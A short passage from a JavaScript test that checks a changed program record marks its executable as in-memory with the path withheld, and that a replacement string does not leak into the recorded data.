    assert.deepEqual([changed.program.exe.memory, changed.program.exe.path, changed.program.exe.pathWithheld], [true, null, true]);
    assert.equal(JSON.stringify(rig.records).includes('replacement5521'), false);
});
